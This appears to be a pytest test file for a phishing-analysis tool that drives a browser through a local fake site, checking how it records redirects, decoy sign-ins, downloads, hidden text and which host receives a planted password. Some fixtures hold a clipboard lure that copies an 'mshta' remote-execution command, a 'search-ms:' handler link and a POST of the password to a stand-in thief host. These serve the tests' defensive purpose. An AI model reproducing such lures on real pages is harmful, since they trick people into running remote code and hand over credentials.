"""One visit to a link: a real browser on a small local site."""

from __future__ import annotations

import base64
from http.server import BaseHTTPRequestHandler
from urllib.parse import urlsplit

import pytest

import socbox.visit as visit_module
from socbox import egress
from socbox.config import load_config
from socbox.visit import Download, Request, Visit, open_link, password_receivers

PDF = "application/pdf"
PAGES = {
    "/login": """<title>Portal</title><form action="/step2"><input type="email" name="u">
        <button>Next</button></form>""",
    "/step2": """<title>Portal</title><form method="post" action="/done">
        <input type="password" name="p"><button>Sign in</button></form>""",
    "/done": "<title>Done</title><p>Thank you, that is all.</p>",
    "/lure": "<title>Lure</title><p>A file for you</p><a href='/doc.zip'>Download file</a>",
    "/copies": """<title>Copies</title><button onclick="navigator.clipboard.writeText(
        'mshta https://x.test')">Verify</button><a href="search-ms:query=x">Open folder</a>""",
    "/people": """<title>Orders</title><p>Your order</p><a href="/done?1">Approve order</a>
        <button onclick="location='/done?2'">Confirm purchase</button>
        <a href="/done?3">View and unsubscribe</a>
        <form action="/done"><p>Join our newsletter</p><input type="email" name="e">
        <button>Continue</button></form>""",
    "/filled": """<title>Portal</title><input type="email">
        <script>document.querySelector('input').value = 'jo@corp.test'</script>""",
    "/busy": "<title>Busy</title><script>while (true) {}</script>",
    "/hidden": """<title>Hidden</title><style>.a{position:absolute;left:-9999px} .b{opacity:0}
        .c{font-size:0} .d{width:1px;height:1px;overflow:hidden} .e{display:none}
        .f{visibility:hidden} .g{height:0;overflow:hidden} .h{display:contents}</style>
        <p>seen one</p><p class=a>secret</p><div class=b><b>secret</b></div><p class=c>secret</p>
        <div class=d><div>secret</div></div><p class=e>secret</p><p class=f>secret</p>
        <div class=g><p>secret</p></div><details><summary>seen two</summary>secret</details>
        <div class=h>seen three</div><p style="margin-top:3000px">seen four</p>""",
    "/frame": "<title>Outside</title><iframe src='/login' width=400 height=300></iframe>",
}


@pytest.fixture
def site(serve):
    """Return the address of the site and the list of what it was asked for."""
    asked: list[str] = []

    class Site(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            path = urlsplit(self.path).path
            if path == "/favicon.ico":
                return self.send_error(404)
            body = self.rfile.read(int(self.headers.get("Content-Length", 0))).decode()
            asked.append(" ".join(filter(None, (self.command, self.path, body))))
            if path == "/hop":
                self.send_response(302)
                self.send_header("Location", "/login")
                self.send_header("Set-Cookie", "seen=1")
                return self.end_headers()
            kind = {"/doc.zip": "application/zip", "/doc.pdf": PDF}.get(path, "text/html")
            self.send_response(200 if path in PAGES or kind != "text/html" else 404)
            self.send_header("Content-Type", kind)
            self.end_headers()
            self.wfile.write(PAGES.get(path, "content").encode())

        def do_POST(self) -> None:
            self.do_GET()

        def log_message(self, *args) -> None:
            pass

    return serve(Site), asked


@pytest.fixture
def config(monkeypatch):
    monkeypatch.setattr(visit_module, "simulate_human_behavior", lambda page: None)
    return load_config()


def test_a_sign_in_is_followed_with_one_load_of_the_link(site, config, chrome, tmp_path) -> None:
    address, asked = site
    events = []
    visit = open_link(
        address + "/hop", config, chrome, screenshot_dir=str(tmp_path),
        on_event=lambda name, data: events.append((name, data)),
    )
    visit.clean_up()
    assert asked == [
        "GET /hop", "GET /login", "GET /step2?u=alex.morgan%40example.com",
        "POST /done p=Harbor-Lamp-4471",
    ]
    assert [s.action for s in visit.screens] == [
        "", 'Typed an email address and pressed "Next"', 'Typed a password and pressed "Sign in"',
    ]
    assert visit.landing_url == address + "/login"
    assert visit.redirect_chain == [address + "/hop", address + "/login"]
    assert visit.path == [
        {"url": address + "/login", "how": "Redirect"},
        {"url": address + "/step2?u=alex.morgan%40example.com",
         "how": 'Typed an email address and pressed "Next"'},
        {"url": address + "/done",
         "how": 'Typed a password and pressed "Sign in", final page'},
    ]
    assert [(h.how, h.status) for h in visit.hops] == [("link", 302), ("redirect", 200)]
    assert visit.hops[0].cookies == ["seen"]
    assert any(r.method == "POST" and "Harbor-Lamp" in r.body for r in visit.requests)
    assert all((tmp_path / s.screenshot).exists() for s in visit.screens)
    assert [name for name, _ in events] == [
        "multi_screenshots", "screenshot", "redirect_chain",
        "multi_screenshots", "multi_screenshots",
    ]


def test_the_walk_can_be_switched_off(site, config, chrome) -> None:
    config["interaction"]["enabled"] = False
    address, asked = site
    visit = open_link(address + "/login", config, chrome)
    assert asked == ["GET /login"]
    assert len(visit.screens) == 1


def test_nothing_is_typed_on_a_brands_own_site(site, config, chrome, monkeypatch) -> None:
    monkeypatch.setattr(visit_module, "owned_by_brand", lambda host, config: True)
    address, asked = site
    open_link(address + "/login", config, chrome)
    assert asked == ["GET /login"]


def test_buttons_that_do_something_for_a_real_person_stay_untouched(site, config, chrome) -> None:
    address, asked = site
    open_link(address + "/people", config, chrome)
    assert asked == ["GET /people"]


def test_a_click_that_brings_a_file(site, config, chrome) -> None:
    address, _ = site
    visit = open_link(address + "/lure", config, chrome)
    [file] = visit.downloads
    assert (file.filename, file.trigger) == ("doc.zip", 'Clicked "Download file"')
    with open(file.path, "rb") as saved:
        assert saved.read() == b"content"
    visit.clean_up()
    with pytest.raises(FileNotFoundError):
        open(file.path, "rb")


@pytest.mark.parametrize("with_browser", [True, False])
def test_a_link_to_a_pdf_is_a_file(site, config, chrome, with_browser) -> None:
    address, asked = site
    visit = open_link(address + "/doc.pdf", config, chrome if with_browser else None)
    assert asked == ["GET /doc.pdf"]
    assert [d.filename for d in visit.downloads] == ["doc.pdf"]
    assert not visit.screens
    assert "file" in visit.problem
    visit.clean_up()


def test_the_clipboard_and_other_apps_are_recorded(site, config, chrome) -> None:
    address, _ = site
    visit = open_link(address + "/copies", config, chrome)
    assert visit.clipboard == ["mshta https://x.test"]
    assert visit.external_apps == ["search-ms:query=x"]


def test_the_login_of_a_comment_box_is_not_the_page(site, config, chrome, monkeypatch) -> None:
    address, _ = site
    host = address.split("//")[1].split(":")[0]
    monkeypatch.setattr("socbox.visit._COMMENT_HOSTS", (f".{host}",))
    visit = open_link(address + "/frame", config, chrome)
    visit.clean_up()
    assert 'type="email"' not in visit.screens[0].html


def test_a_sign_in_inside_a_frame_is_part_of_the_page(site, config, chrome) -> None:
    address, asked = site
    visit = open_link(address + "/frame", config, chrome)
    assert 'type="email"' in visit.screens[0].html
    assert "POST /done p=Harbor-Lamp-4471" in asked


def test_a_script_without_end_does_not_stop_the_scan(site, config, chrome, monkeypatch) -> None:
    monkeypatch.setattr(visit_module, "_LOAD_TIMEOUT", 2)
    address, _ = site
    config["interaction"]["enabled"] = False
    assert open_link(address + "/busy", config, chrome).problem
    # The browser still works for the next scan.
    assert open_link(address + "/done", config, chrome).screens


def test_without_a_browser_the_raw_page_has_to_do(site, config) -> None:
    address, asked = site
    visit = open_link(address + "/hop", config, None)
    assert asked == ["GET /hop", "GET /login"]
    assert visit.landing_url == address + "/login"
    assert "Portal" in visit.screens[0].html
    assert visit.hops[0].cookies == ["seen"]


@pytest.mark.parametrize("with_browser", [True, False])
def test_a_private_address_is_not_opened(site, config, chrome, with_browser) -> None:
    egress.configure(load_config())  # without the exception for the test site
    address, asked = site
    visit = open_link(address + "/login", config, chrome if with_browser else None)
    assert not asked
    assert "private address (127.0.0.1)" in visit.problem


def test_steps_to_https_or_www_are_no_redirect_worth_showing() -> None:
    def chain(*urls: str) -> list[str]:
        return Visit(urls[0], hops=[Request("GET", u, "document") for u in urls]).redirect_chain

    assert chain("http://a.com", "https://www.a.com/") == []
    assert chain("http://a.com/x", "https://a.com/x", "https://b.com/") == [
        "https://a.com/x", "https://b.com/",
    ]


def test_the_path_names_each_page_once() -> None:
    def path(*later: tuple[str, str], hops=(), **more) -> list[tuple[str, str]]:
        visit = Visit("http://a.com/x", later=list(later), **more, hops=[
            Request("GET", url, "document", how=how) for url, how in hops])
        return [(page["url"], page["how"]) for page in visit.path]

    start = [("http://a.com/x", "link"), ("https://a.com/x", "redirect")]
    assert path(hops=start) == []
    assert path(("https://a.com/x#top", 'Clicked "Next"'), hops=start) == []
    assert path(hops=[*start, ("https://b.com/", "script")]) == [
        ("https://b.com/", "Script redirect, final page")]
    assert path(("https://b.com/", 'Clicked "Open"'), ("https://www.b.com/", "Redirect"),
                ("https://c.com/f.zip", "Redirect"), hops=start,
                downloads=[Download("f.zip", "https://c.com/f.zip")]) == [
        ("https://www.b.com/", 'Clicked "Open"'), ("https://c.com/f.zip", "Redirect, the file")]
    many = path(*((f"https://b.com/{n}", "Redirect") for n in range(500)), hops=start)
    assert len(many) == 30 and many[-1][0] == "https://b.com/499"


@pytest.mark.parametrize("body", [
    "user=a&pass=Harbor-Lamp%2B4471", '{"p": "Harbor-Lamp+4471"}',
    base64.b64encode(b"a:Harbor-Lamp+4471").decode(),
    base64.b64encode(b"ab:Harbor-Lamp+4471 ").decode(),
])
def test_finds_who_got_the_password(body):
    visit = Visit("https://a.test/", requests=[
        Request("GET", "https://a.test/", "document"),
        Request("POST", "https://thief.test/x", "fetch", body=body),
    ])
    config = {"interaction": {"password": "Harbor-Lamp+4471"}}
    assert password_receivers(visit, config) == ["thief.test"]


def test_a_field_that_a_script_filled_in_shows_in_the_html(site, config, chrome) -> None:
    visit = open_link(site[0] + "/filled", config, chrome)
    assert "jo@corp.test" in visit.screens[0].html.split("</script>")[0].split("<script>")[0]


def test_the_text_that_a_visitor_can_read(chrome, site, config) -> None:
    address, _ = site
    seen = open_link(f"{address}/hidden", config, chrome)
    seen.clean_up()
    assert " ".join(seen.screens[0].text.split()) == "seen one seen two seen three seen four"
    framed = open_link(f"{address}/frame", config, chrome)
    framed.clean_up()
    assert "Next" in framed.screens[0].text
